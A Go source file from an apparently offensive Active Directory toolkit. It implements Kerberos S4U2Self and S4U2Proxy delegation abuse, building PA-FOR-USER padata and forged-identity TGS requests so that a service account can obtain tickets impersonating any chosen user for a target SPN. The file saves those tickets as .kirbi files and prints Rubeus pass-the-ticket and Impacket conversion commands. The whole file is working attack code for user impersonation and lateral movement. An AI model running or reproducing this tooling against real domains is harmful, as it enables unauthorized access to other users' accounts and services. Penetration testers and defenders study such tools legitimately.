package delegation

import (
	"crypto/hmac"
	"crypto/md5"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"os"
	"strings"
	"time"
	"unicode/utf16"

	"github.com/jcmturner/gofork/encoding/asn1"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/credentials"
	"github.com/jcmturner/gokrb5/v8/iana/chksumtype"
	"github.com/jcmturner/gokrb5/v8/iana/flags"
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/iana/patype"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/jcmturner/gokrb5/v8/types"
)

type S4UConfig struct {
	TargetSPN        string
	Username         string
	Domain           string
	Password         string
	Hash             string
	TargetUser       string
	DomainController string
	Cache            string
	KeytabPath       string
}

type S4UResult struct {
	TGT         []byte
	TGS         []byte
	SessionKey  []byte
	CcachePath  string
	Username    string
	Impersonate string
}

// PerformS4U2Self obtains a service ticket for TargetUser via the S4U2Self
// (protocol transition) extension. Requires a ccache with a TGT for the
// service account performing impersonation.
func PerformS4U2Self(cfg *S4UConfig) (*S4UResult, error) {
	if cfg.Cache == "" {
		return nil, fmt.Errorf("S4U2Self requires a ccache (use -C <path>); obtain a TGT first with: ted pkinit / kinit")
	}
	realm := strings.ToUpper(cfg.Domain)

	tgt, sessionKey, cname, err := tgtFromCCache(cfg.Cache, realm)
	if err != nil {
		return nil, fmt.Errorf("load TGT from ccache: %w", err)
	}

	krbCfg := minimalKRBConfig(realm, cfg.DomainController)

	// S4U2Self: sname = the service account itself (not the target)
	sname := types.PrincipalName{
		NameType:   nametype.KRB_NT_PRINCIPAL,
		NameString: []string{cfg.Username},
	}

	tgsReq, err := messages.NewTGSReq(cname, realm, krbCfg, tgt, sessionKey, sname, false)
	if err != nil {
		return nil, fmt.Errorf("build TGS-REQ: %w", err)
	}

	// Add S4U2Self flags: forwardable + constrained-delegation
	types.SetFlag(&tgsReq.ReqBody.KDCOptions, flags.Forwardable)

	// Build and append PA-FOR-USER padata
	paForUser, err := buildPAForUser(cfg.TargetUser, realm, sessionKey)
	if err != nil {
		return nil, fmt.Errorf("build PA-FOR-USER: %w", err)
	}
	tgsReq.PAData = append(tgsReq.PAData, paForUser)

	reqBytes, err := tgsReq.Marshal()
	if err != nil {
		return nil, fmt.Errorf("marshal TGS-REQ: %w", err)
	}

	respBytes, err := sendKDCRequest(cfg.DomainController, reqBytes)
	if err != nil {
		return nil, fmt.Errorf("send TGS-REQ to KDC: %w", err)
	}

	var tgsRep messages.TGSRep
	if err := tgsRep.Unmarshal(respBytes); err != nil {
		// Try parsing as KRBError
		var krbErr messages.KRBError
		if e2 := krbErr.Unmarshal(respBytes); e2 == nil {
			return nil, fmt.Errorf("KDC error: %s (%d)", krbErr.EText, krbErr.ErrorCode)
		}
		return nil, fmt.Errorf("parse TGS-REP: %w", err)
	}

	ticketBytes, _ := tgsRep.Ticket.Marshal()
	label := strings.ReplaceAll(cfg.TargetUser, "@", "_") + "-s4u2self"
	kirbiPath := persistTGS(ticketBytes, label)
	return &S4UResult{
		TGS:         ticketBytes,
		SessionKey:  sessionKey.KeyValue,
		CcachePath:  kirbiPath,
		Username:    cfg.Username,
		Impersonate: cfg.TargetUser,
	}, nil
}

// PerformS4U2Proxy uses an S4U2Self ticket to obtain a service ticket for
// the target SPN on behalf of the impersonated user (protocol transition).
func PerformS4U2Proxy(cfg *S4UConfig) (*S4UResult, error) {
	// Phase 1: S4U2Self to get impersonation ticket
	selfResult, err := PerformS4U2Self(cfg)
	if err != nil {
		return nil, fmt.Errorf("S4U2Self phase: %w", err)
	}

	realm := strings.ToUpper(cfg.Domain)
	tgt, sessionKey, cname, err := tgtFromCCache(cfg.Cache, realm)
	if err != nil {
		return nil, fmt.Errorf("load TGT: %w", err)
	}

	// Parse the S4U2Self ticket for use as additional-ticket
	var s4uTicket messages.Ticket
	if err := s4uTicket.Unmarshal(selfResult.TGS); err != nil {
		return nil, fmt.Errorf("parse S4U2Self ticket: %w", err)
	}

	krbCfg := minimalKRBConfig(realm, cfg.DomainController)

	spn := cfg.TargetSPN
	if !strings.Contains(spn, "/") {
		spn = "cifs/" + spn
	}
	spnParts := strings.SplitN(spn, "/", 2)
	sname := types.PrincipalName{
		NameType:   nametype.KRB_NT_SRV_INST,
		NameString: spnParts,
	}

	tgsReq, err := messages.NewTGSReq(cname, realm, krbCfg, tgt, sessionKey, sname, false)
	if err != nil {
		return nil, fmt.Errorf("build S4U2Proxy TGS-REQ: %w", err)
	}

	// cname-in-addl-tkt flag (RFC 6806 / MS-SFU §2.2.3) = bit 14 of KDCOptions
	setCnameinAddlTkt(&tgsReq.ReqBody.KDCOptions)
	tgsReq.ReqBody.AdditionalTickets = []messages.Ticket{s4uTicket}

	reqBytes, err := tgsReq.Marshal()
	if err != nil {
		return nil, fmt.Errorf("marshal S4U2Proxy TGS-REQ: %w", err)
	}

	respBytes, err := sendKDCRequest(cfg.DomainController, reqBytes)
	if err != nil {
		return nil, fmt.Errorf("send S4U2Proxy TGS-REQ: %w", err)
	}

	var tgsRep messages.TGSRep
	if err := tgsRep.Unmarshal(respBytes); err != nil {
		var krbErr messages.KRBError
		if e2 := krbErr.Unmarshal(respBytes); e2 == nil {
			return nil, fmt.Errorf("KDC S4U2Proxy error: %s (%d)", krbErr.EText, krbErr.ErrorCode)
		}
		return nil, fmt.Errorf("parse S4U2Proxy TGS-REP: %w", err)
	}

	ticketBytes, _ := tgsRep.Ticket.Marshal()
	spnSafe := strings.ReplaceAll(strings.ReplaceAll(cfg.TargetSPN, "/", "_"), ".", "_")
	label := strings.ReplaceAll(cfg.TargetUser, "@", "_") + "-s4u2proxy-" + spnSafe
	kirbiPath := persistTGS(ticketBytes, label)
	return &S4UResult{
		TGS:         ticketBytes,
		SessionKey:  sessionKey.KeyValue,
		CcachePath:  kirbiPath,
		Username:    cfg.Username,
		Impersonate: cfg.TargetUser,
	}, nil
}

// buildPAForUser constructs the PA-FOR-USER padata element (MS-SFU §2.2.1).
// The HMAC-MD5 checksum uses the TGT session key over UTF-16LE encoded fields.
func buildPAForUser(targetUser, realm string, sessionKey types.EncryptionKey) (types.PAData, error) {
	userParts := strings.SplitN(targetUser, "@", 2)
	userName := userParts[0]

	// MS-SFU §2.2.1: userName name-type MUST be KRB_NT_PRINCIPAL (1)
	cname := types.PrincipalName{
		NameType:   nametype.KRB_NT_PRINCIPAL,
		NameString: []string{userName},
	}

	// Checksum input per MS-SFU §2.2.1:
	//   LE32(name-type) | for each name: LE16(byte_len)+UTF16LE | LE16(byte_len)+realm | LE16(byte_len)+"Kerberos"
	var checksumInput []byte
	ntBytes := make([]byte, 4)
	binary.LittleEndian.PutUint32(ntBytes, uint32(cname.NameType))
	checksumInput = append(checksumInput, ntBytes...)
	lenBuf := make([]byte, 2)
	for _, part := range cname.NameString {
		utf16Bytes := encodeUTF16LE(part)
		binary.LittleEndian.PutUint16(lenBuf, uint16(len(utf16Bytes)))
		checksumInput = append(checksumInput, lenBuf...)
		checksumInput = append(checksumInput, utf16Bytes...)
	}
	realmUTF16 := encodeUTF16LE(realm)
	binary.LittleEndian.PutUint16(lenBuf, uint16(len(realmUTF16)))
	checksumInput = append(checksumInput, lenBuf...)
	checksumInput = append(checksumInput, realmUTF16...)
	authPkgUTF16 := encodeUTF16LE("Kerberos")
	binary.LittleEndian.PutUint16(lenBuf, uint16(len(authPkgUTF16)))
	checksumInput = append(checksumInput, lenBuf...)
	checksumInput = append(checksumInput, authPkgUTF16...)

	mac := hmac.New(md5.New, sessionKey.KeyValue)
	mac.Write(checksumInput)
	checksum := mac.Sum(nil)

	paForUser := paForUserASN{
		UserName:    cname,
		UserRealm:   realm,
		CkSum:       checksumASN{CkSumType: int(chksumtype.KERB_CHECKSUM_HMAC_MD5), Checksum: checksum},
		AuthPackage: "Kerberos",
	}

	encoded, err := asn1.Marshal(paForUser)
	if err != nil {
		return types.PAData{}, fmt.Errorf("marshal PA-FOR-USER: %w", err)
	}

	return types.PAData{
		PADataType:  patype.PA_FOR_USER,
		PADataValue: encoded,
	}, nil
}

type paForUserASN struct {
	UserName    types.PrincipalName `asn1:"explicit,tag:0"`
	UserRealm   string              `asn1:"generalstring,explicit,tag:1"`
	CkSum       checksumASN         `asn1:"explicit,tag:2"`
	AuthPackage string              `asn1:"generalstring,explicit,tag:3"`
}

type checksumASN struct {
	CkSumType int    `asn1:"explicit,tag:0"`
	Checksum  []byte `asn1:"explicit,tag:1"`
}

// encodeUTF16LE encodes a string to UTF-16LE bytes.
func encodeUTF16LE(s string) []byte {
	runes := utf16.Encode([]rune(s))
	b := make([]byte, len(runes)*2)
	for i, r := range runes {
		binary.LittleEndian.PutUint16(b[i*2:], r)
	}
	return b
}

// tgtFromCCache loads the TGT, its session key, and client principal from a ccache file.
func tgtFromCCache(ccachePath, realm string) (messages.Ticket, types.EncryptionKey, types.PrincipalName, error) {
	ccache, err := credentials.LoadCCache(ccachePath)
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, types.PrincipalName{}, fmt.Errorf("load ccache %s: %w", ccachePath, err)
	}

	cname := ccache.GetClientPrincipalName()

	for _, cred := range ccache.GetEntries() {
		sname := cred.Server.PrincipalName
		if len(sname.NameString) >= 2 &&
			sname.NameString[0] == "krbtgt" &&
			strings.EqualFold(sname.NameString[1], realm) {
			var tkt messages.Ticket
			if err := tkt.Unmarshal(cred.Ticket); err != nil {
				return messages.Ticket{}, types.EncryptionKey{}, cname, fmt.Errorf("parse TGT ticket: %w", err)
			}
			return tkt, cred.Key, cname, nil
		}
	}

	return messages.Ticket{}, types.EncryptionKey{}, cname, fmt.Errorf("no TGT found in ccache %s for realm %s", ccachePath, realm)
}

// minimalKRBConfig creates a minimal gokrb5 Config pointing at the KDC.
func minimalKRBConfig(realm, kdc string) *config.Config {
	if kdc == "" {
		kdc = strings.ToLower(realm)
	}
	host := kdc
	if !strings.Contains(host, ":") {
		host = host + ":88"
	}
	cfg := config.New()
	cfg.LibDefaults.DefaultRealm = realm
	cfg.LibDefaults.NoAddresses = true
	cfg.Realms = []config.Realm{
		{
			Realm: realm,
			KDC:   []string{host},
		},
	}
	return cfg
}

func sendKDCRequest(host string, reqBytes []byte) ([]byte, error) {
	addr := host
	if !strings.Contains(addr, ":") {
		addr = addr + ":88"
	}

	conn, err := net.DialTimeout("tcp", addr, 10*time.Second)
	if err != nil {
		return nil, fmt.Errorf("connect to KDC %s: %w", addr, err)
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(30 * time.Second))

	lenBuf := make([]byte, 4)
	binary.BigEndian.PutUint32(lenBuf, uint32(len(reqBytes)))
	if _, err := conn.Write(lenBuf); err != nil {
		return nil, fmt.Errorf("write length: %w", err)
	}
	if _, err := conn.Write(reqBytes); err != nil {
		return nil, fmt.Errorf("write message: %w", err)
	}

	if _, err := io.ReadFull(conn, lenBuf); err != nil {
		return nil, fmt.Errorf("read response length: %w", err)
	}
	respLen := binary.BigEndian.Uint32(lenBuf)
	if respLen > 1<<20 {
		return nil, fmt.Errorf("response too large: %d bytes", respLen)
	}
	respBytes := make([]byte, respLen)
	if _, err := io.ReadFull(conn, respBytes); err != nil {
		return nil, fmt.Errorf("read response: %w", err)
	}
	return respBytes, nil
}

func parseSPN(spn string) (string, string) {
	parts := strings.SplitN(spn, "/", 2)
	if len(parts) == 2 {
		return parts[0], parts[1]
	}
	return "cifs", spn
}

// setCnameinAddlTkt sets the cname-in-addl-tkt KDC option (bit 14) for S4U2Proxy.
func setCnameinAddlTkt(opts *asn1.BitString) {
	if opts.BitLength < 32 {
		old := opts.Bytes
		opts.Bytes = make([]byte, 4)
		copy(opts.Bytes, old)
		opts.BitLength = 32
	}
	// bit 14 from MSB = byte[1], bit 1
	opts.Bytes[1] |= 0x02
}

// persistTGS writes raw Kerberos ticket bytes to a .kirbi file and prints
// a base64 representation for direct use with Rubeus. Returns the file path.
func persistTGS(ticketBytes []byte, label string) string {
	path := label + ".kirbi"
	if err := os.WriteFile(path, ticketBytes, 0600); err != nil {
		fmt.Printf("[!] Could not save ticket to %s: %v\n", path, err)
		return ""
	}
	b64 := base64.StdEncoding.EncodeToString(ticketBytes)
	fmt.Printf("[+] Ticket saved: %s\n", path)
	fmt.Printf("[*] Rubeus:   Rubeus.exe ptt /ticket:%s\n", b64)
	fmt.Printf("[*] Impacket: KRB5CCNAME=<ccache> python3 getST.py — or convert with:\n")
	fmt.Printf("              impacket-ticketConverter %s %s.ccache\n", path, label)
	return path
}

// unused but kept for reference
var _ = hex.EncodeToString
